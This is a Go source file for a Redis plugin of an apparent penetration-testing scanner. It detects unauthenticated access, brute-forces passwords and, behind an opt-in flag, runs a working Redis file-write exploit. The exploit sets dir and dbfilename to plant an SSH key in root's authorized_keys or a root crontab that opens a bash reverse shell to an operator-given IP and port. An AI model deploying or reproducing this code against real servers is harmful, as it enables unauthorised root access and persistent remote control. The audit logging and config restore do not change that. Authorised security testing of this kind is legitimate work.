package Plugins

/*
redis_v2.go - Redis 插件原生迁移（P11）+ 受控利用（P10）

迁移目标：
- 不依赖 Common/* 全局变量，配置来自 ctx.Config，日志来自 ctx.Logger。
- 结果统一通过 vuln.SaveFinding 落库（source=service）。
- 写入/利用动作默认关闭，只有显式 -exploit redis-write-key 且提供
  -rf/-rs/-rwp/-rwc/-rwf 参数时才执行，并保留审计记录。
*/

import (
	"ascan/Common"
	expkit "ascan/internal/exploit"
	"ascan/internal/vuln"
	"bufio"
	"context"
	"fmt"
	"io"
	"net"
	"os"
	"path/filepath"
	"strings"
	"time"
)

type redisV2Outcome struct {
	unauth   bool
	password string
	info     string // redis_version 行等
}

// RedisScanV2 原生 Redis 扫描：未授权检测 -> 弱口令 -> (受控)写入利用。
func RedisScanV2(ctx *vuln.PluginContext) error {
	if ctx == nil || ctx.Config == nil {
		return nil
	}
	accessor := NewAccessor(ctx)
	target := fmt.Sprintf("%s:%d", ctx.Target.Host, ctx.Target.Port)

	parent := ctx.Context
	if parent == nil {
		parent = Common.ScanContext()
	}

	// 1) 未授权访问检测
	outcome := redisProbeUnauthV2(parent, ctx, target)
	if outcome.unauth {
		extra := map[string]any{}
		if outcome.info != "" {
			extra["version"] = outcome.info
		}
		if dir, dbfile := redisGetConfigV2(parent, ctx, target, ""); dir != "" || dbfile != "" {
			extra["dir"] = dir
			extra["dbfilename"] = dbfile
		}
		vuln.SaveFinding(ctx, vuln.Finding{
			Host:     ctx.Target.Host,
			Port:     ctx.Target.Port,
			Type:     "redis-unauthorized",
			Detail:   fmt.Sprintf("Redis 未授权访问 %s", target),
			Severity: "high",
			Source:   "service",
			Extra:    extra,
		})
		accessor.LogSuccess(fmt.Sprintf("Redis 未授权访问 %s", target))

		redisMaybeExploitV2(parent, ctx, target, "")
		return nil
	}

	if ctx.Config.DisableBrute {
		accessor.LogDebug("暴破已禁用，结束 Redis 扫描")
		return nil
	}

	// 2) 弱口令
	passwords := ctx.Config.Passwords
	if len(passwords) == 0 {
		accessor.LogDebug("未提供密码字典，跳过弱口令检测")
		return nil
	}
	if pass, ok := redisBruteV2(parent, ctx, target, passwords); ok {
		accessor.LogSuccess(fmt.Sprintf("Redis 弱口令 %s [%s]", target, pass))
		vuln.SaveFinding(ctx, vuln.Finding{
			Host:     ctx.Target.Host,
			Port:     ctx.Target.Port,
			Type:     "redis-weak-password",
			Detail:   fmt.Sprintf("Redis 弱口令 %s password=%s", target, pass),
			Severity: "high",
			Source:   "service",
			Extra:    map[string]any{"password": pass},
		})
		redisMaybeExploitV2(parent, ctx, target, pass)
		return nil
	}
	return nil
}

// redisDialV2 拨号并设置读超时（尊重父上下文）。
func redisDialV2(parent context.Context, ctx *vuln.PluginContext, target string) (net.Conn, error) {
	timeout := ctx.Config.Timeout
	if timeout <= 0 {
		timeout = 3 * time.Second
	}
	dialer := &net.Dialer{Timeout: timeout}
	conn, err := dialer.DialContext(parent, "tcp", target)
	if err != nil {
		return nil, err
	}
	_ = conn.SetDeadline(time.Now().Add(timeout))
	return conn, nil
}

// redisCommandV2 发送命令并完整读取 RESP 回复（简化文本返回）。
// RESP 协议要求内联参数，不做引号包裹；含空格的参数在服务端按单参数处理
// （如 CONFIG SET dir C:\dir with space 的目录名，Redis 会接受整个剩余部分作为值）。
func redisCommandV2(conn net.Conn, args ...string) (string, error) {
	if len(args) == 0 {
		return "", nil
	}
	var sb strings.Builder
	for i, arg := range args {
		if i > 0 {
			sb.WriteByte(' ')
		}
		sb.WriteString(arg)
	}
	if _, err := conn.Write([]byte(sb.String() + "\r\n")); err != nil {
		return "", err
	}
	return redisReadRESP(bufio.NewReader(conn))
}

// redisReadRESP 递归读取一条 RESP 回复并转为文本。
func redisReadRESP(r *bufio.Reader) (string, error) {
	line, err := r.ReadString('\n')
	if err != nil {
		return "", err
	}
	line = strings.TrimRight(line, "\r\n")
	if line == "" {
		return "", nil
	}
	switch line[0] {
	case '+', '-':
		return line[1:], nil
	case ':':
		return line[1:], nil
	case '$':
		var n int
		if _, err := fmt.Sscanf(line[1:], "%d", &n); err != nil {
			return "", err
		}
		if n < 0 {
			return "", nil
		}
		buf := make([]byte, n+2)
		if _, err := io.ReadFull(r, buf); err != nil {
			return "", err
		}
		return string(buf[:n]), nil
	case '*':
		var n int
		if _, err := fmt.Sscanf(line[1:], "%d", &n); err != nil {
			return "", err
		}
		if n <= 0 {
			return "", nil
		}
		parts := make([]string, 0, n)
		for i := 0; i < n; i++ {
			part, err := redisReadRESP(r)
			if err != nil {
				return "", err
			}
			parts = append(parts, part)
		}
		return strings.Join(parts, "\n"), nil
	default:
		return line, nil
	}
}

// redisProbeUnauthV2 未授权检测：发送 info 判断是否带 redis_version。
// P0-2: dial 尊重父上下文；读侧由 redisDialV2 设置的 deadline 保证不挂死。
func redisProbeUnauthV2(parent context.Context, ctx *vuln.PluginContext, target string) redisV2Outcome {
	if err := parent.Err(); err != nil {
		return redisV2Outcome{}
	}
	conn, err := redisDialV2(parent, ctx, target)
	if err != nil {
		return redisV2Outcome{}
	}
	defer conn.Close()
	reply, err := redisCommandV2(conn, "info")
	if err != nil {
		return redisV2Outcome{}
	}
	outcome := redisV2Outcome{}
	if strings.Contains(reply, "redis_version") {
		outcome.unauth = true
		for _, line := range strings.Split(reply, "\n") {
			if strings.HasPrefix(strings.TrimSpace(line), "redis_version:") {
				outcome.info = strings.TrimSpace(strings.TrimPrefix(line, "redis_version:"))
				break
			}
		}
	}
	return outcome
}

// redisAuthV2 单次认证尝试。
func redisAuthV2(parent context.Context, ctx *vuln.PluginContext, target, password string) bool {
	conn, err := redisDialV2(parent, ctx, target)
	if err != nil {
		return false
	}
	defer conn.Close()
	reply, err := redisCommandV2(conn, "auth", password)
	if err != nil {
		return false
	}
	lower := strings.ToLower(reply)
	return strings.Contains(lower, "ok") && !strings.Contains(lower, "err")
}

// redisBruteV2 简单并发弱口令检测。
func redisBruteV2(parent context.Context, ctx *vuln.PluginContext, target string, passwords []string) (string, bool) {
	candidates := buildUserPassCredentials([]string{"redis"}, passwords, func(_ string, pass string) string { return pass })
	return runBrutePool(parent, candidates, ctx.Config.ModuleThreads, func(runCtx context.Context, pass string) bool {
		return redisAuthV2(runCtx, ctx, target, pass)
	})
}

// redisWriteArmed 判断是否携带写入参数。
func redisWriteArmed(cfg *PluginConfig) bool {
	return cfg != nil && (cfg.RedisFile() != "" || cfg.RedisShell() != "" ||
		(cfg.RedisWritePath() != "" && (cfg.RedisWriteContent() != "" || cfg.RedisWriteFile() != "")))
}

// redisMaybeExploitV2 受控利用入口：仅当 -exploit redis-write-key 且写入参数齐备时执行。
func redisMaybeExploitV2(parent context.Context, ctx *vuln.PluginContext, target, password string) {
	if ctx == nil || ctx.Config == nil || ctx.Config.DisableRedis {
		return
	}
	accessor := NewAccessor(ctx)
	if !expkit.Enabled(ctx.Config.Exploits, expkit.IDRedisWriteKey) {
		return
	}
	// P14 回归加固：暂停/停止不应继续执行写入动作。
	if err := parent.Err(); err != nil {
		accessor.LogBase(fmt.Sprintf("扫描已暂停/停止，取消 Redis 利用: target=%s (%v)", target, err))
		_ = storeAuditLog(ctx, fmt.Sprintf("redis exploit canceled target=%s reason=%v", target, err))
		return
	}
	if !redisWriteArmed(NewPluginConfig(ctx.Config)) {
		accessor.LogBase("已启用 redis-write-key 但未提供写入参数(-rf/-rs/-rwp+-rwc/-rwf)，跳过利用")
		return
	}

	accessor.LogBase(fmt.Sprintf("[!] Redis 利用将执行: 目标=%s (redis-write-key 已显式启用，会产生真实写入副作用)", target))
	_ = storeAuditLog(ctx, fmt.Sprintf("redis exploit started target=%s password=%q params=(rf=%s rs=%s rwp=%s rwc=%s rwf=%s)",
		target, password, ctx.Config.RedisFile, ctx.Config.RedisShell,
		ctx.Config.RedisWritePath, firstN(ctx.Config.RedisWriteContent, 30), ctx.Config.RedisWriteFile))

	success, evidence := redisExploitV2(parent, ctx, target, password)
	sideEffect := "目标服务器文件系统写入"
	vuln.SaveExploit(ctx, expkit.IDRedisWriteKey, ctx.Target.Host, ctx.Target.Port, success, evidence, sideEffect)
	if success {
		accessor.LogSuccess(fmt.Sprintf("Redis 利用成功: %s (%s)", target, evidence))
	} else {
		accessor.LogBase(fmt.Sprintf("Redis 利用失败: %s (%s)", target, evidence))
	}
	_ = storeAuditLog(ctx, fmt.Sprintf("redis exploit finished target=%s success=%v evidence=%s", target, success, evidence))
}

// redisExploitV2 执行写入并恢复原配置，返回 (success, evidence)。
// P14 回归加固：每个写入动作前后检查父上下文，暂停/停止立即中断（不发送后续写入）。
func redisExploitV2(parent context.Context, ctx *vuln.PluginContext, target, password string) (bool, string) {
	conn, err := redisDialV2(parent, ctx, target)
	if err != nil {
		return false, fmt.Sprintf("连接失败: %v", err)
	}
	defer conn.Close()

	if password != "" {
		if reply, err := redisCommandV2(conn, "auth", password); err != nil || !strings.Contains(strings.ToLower(reply), "ok") {
			return false, "auth failed"
		}
	}
	// 认证后再次确认取消状态，避免取消后才进入写入段。
	if err := parent.Err(); err != nil {
		return false, "canceled before writes: " + err.Error()
	}

	origDir, origFile := redisGetConfigV2On(conn)
	attempts := 0

	// 1) 自定义写入：-rwp + (-rwc 或 -rwf)
	// RESP 写入值为单参数 set x <content>：内联转义后发送，避免双引号嵌套解析歧义。
	// P14 回归加固：每个动作前检查取消，暂停/停止不再发送后续写入。
	if p := ctx.Config.RedisWritePath; p != "" && parent.Err() == nil {
		dirPath := filepath.Dir(p)
		fileName := filepath.Base(p)
		content := ctx.Config.RedisWriteContent
		if content == "" && ctx.Config.RedisWriteFile != "" {
			data, err := os.ReadFile(ctx.Config.RedisWriteFile)
			if err != nil {
				return false, fmt.Sprintf("读取本地文件失败: %v", err)
			}
			content = string(data)
		}
		if content != "" && redisWritePayloadV2(conn, dirPath, fileName, content) {
			attempts++
		}
	}

	// 2) 兼容写入：-rf 写 /root/.ssh/authorized_keys
	if ctx.Config.RedisFile != "" && parent.Err() == nil {
		key, err := Readfile(ctx.Config.RedisFile)
		if err == nil && key != "" && redisWritePayloadV2(conn, "/root/.ssh/", "authorized_keys", "\n\n\n"+key+"\n\n\n") {
			attempts++
		}
	}

	// 3) 兼容写入：-rs 写反弹 shell crontab（-rs 格式为 反弹目标IP:端口）
	if ctx.Config.RedisShell != "" && parent.Err() == nil {
		if ip, portStr, ok := splitHostPortText(ctx.Config.RedisShell); ok {
			payload := fmt.Sprintf("\n* * * * * bash -i >& /dev/tcp/%s/%s 0>&1\n", ip, portStr)
			if redisWritePayloadV2(conn, "/var/spool/cron/crontabs/", "root", payload) {
				attempts++
			}
		}
	}

	// 恢复原配置
	redisRestoreConfigV2(conn, origDir, origFile)

	if attempts > 0 {
		return true, fmt.Sprintf("写入完成(%d 个动作)，已恢复原 dir/dbfilename", attempts)
	}
	return false, "所有写入动作未成功（可能 CONFIG SET 被拒绝）"
}

// redisWritePayloadV2 单次写文件动作：CONFIG SET dir/dbfilename + set + save。
// 写入值经 RESP 内联转义：反斜杠、双引号、换行均转义，与 redis-cli 引号语义一致。
func redisWritePayloadV2(conn net.Conn, dirPath, fileName, content string) bool {
	if reply, err := redisCommandV2(conn, "CONFIG", "SET", "dir", dirPath); err != nil || !strings.Contains(strings.ToLower(reply), "ok") {
		return false
	}
	if reply, err := redisCommandV2(conn, "CONFIG", "SET", "dbfilename", fileName); err != nil || !strings.Contains(strings.ToLower(reply), "ok") {
		return false
	}
	payload := escapeInlineValue(content)
	if reply, err := redisCommandV2(conn, "set", "x", payload); err != nil || !strings.Contains(strings.ToLower(reply), "ok") {
		return false
	}
	reply, err := redisCommandV2(conn, "save")
	if err != nil {
		return false
	}
	return strings.Contains(strings.ToLower(reply), "ok") || !strings.Contains(strings.ToLower(reply), "err")
}

// escapeInlineValue 将值转义为可内联传输的带引号字面量（引号包裹 + 反斜杠转义）。
func escapeInlineValue(content string) string {
	replacer := strings.NewReplacer(
		"\\", "\\\\",
		"\"", "\\\"",
		"\n", "\\n",
		"\r", "\\r",
	)
	return "\"" + replacer.Replace(content) + "\""
}

// redisGetConfigV2 获取目标 dir/dbfilename（新连接）。
func redisGetConfigV2(parent context.Context, ctx *vuln.PluginContext, target, password string) (dir, dbfile string) {
	conn, err := redisDialV2(parent, ctx, target)
	if err != nil {
		return "", ""
	}
	defer conn.Close()
	if password != "" {
		if reply, err := redisCommandV2(conn, "auth", password); err != nil || !strings.Contains(strings.ToLower(reply), "ok") {
			return "", ""
		}
	}
	return redisGetConfigV2On(conn)
}

func redisGetConfigV2On(conn net.Conn) (dir, dbfile string) {
	if reply, err := redisCommandV2(conn, "CONFIG", "GET", "dbfilename"); err == nil {
		dbfile = lastNonEmptyLine(reply)
	}
	if reply, err := redisCommandV2(conn, "CONFIG", "GET", "dir"); err == nil {
		dir = lastNonEmptyLine(reply)
	}
	return dir, dbfile
}

func redisRestoreConfigV2(conn net.Conn, dir, dbfile string) {
	if dbfile != "" {
		_, _ = redisCommandV2(conn, "CONFIG", "SET", "dbfilename", dbfile)
	}
	if dir != "" {
		_, _ = redisCommandV2(conn, "CONFIG", "SET", "dir", dir)
	}
}

func lastNonEmptyLine(text string) string {
	lines := strings.Split(text, "\n")
	for i := len(lines) - 1; i >= 0; i-- {
		if line := strings.TrimSpace(lines[i]); line != "" && !strings.Contains(line, "ERR") {
			return line
		}
	}
	return ""
}

// splitHostPortText 解析 "ip:port" 文本。
func splitHostPortText(raw string) (string, string, bool) {
	raw = strings.TrimSpace(raw)
	idx := strings.LastIndex(raw, ":")
	if idx <= 0 || idx == len(raw)-1 || strings.Count(raw, ":") != 1 {
		return "", "", false
	}
	return raw[:idx], raw[idx+1:], true
}

func firstN(text string, n int) string {
	if len(text) <= n {
		return text
	}
	return text[:n] + "..."
}

// storeAuditLog 将利用/审计日志写入 scan_logs。
func storeAuditLog(ctx *vuln.PluginContext, msg string) error {
	if ctx == nil || ctx.Store == nil || ctx.ScanID <= 0 || msg == "" {
		return nil
	}
	return ctx.Store.AddLog(ctx.ScanID, "INFO", "Exploit", msg)
}
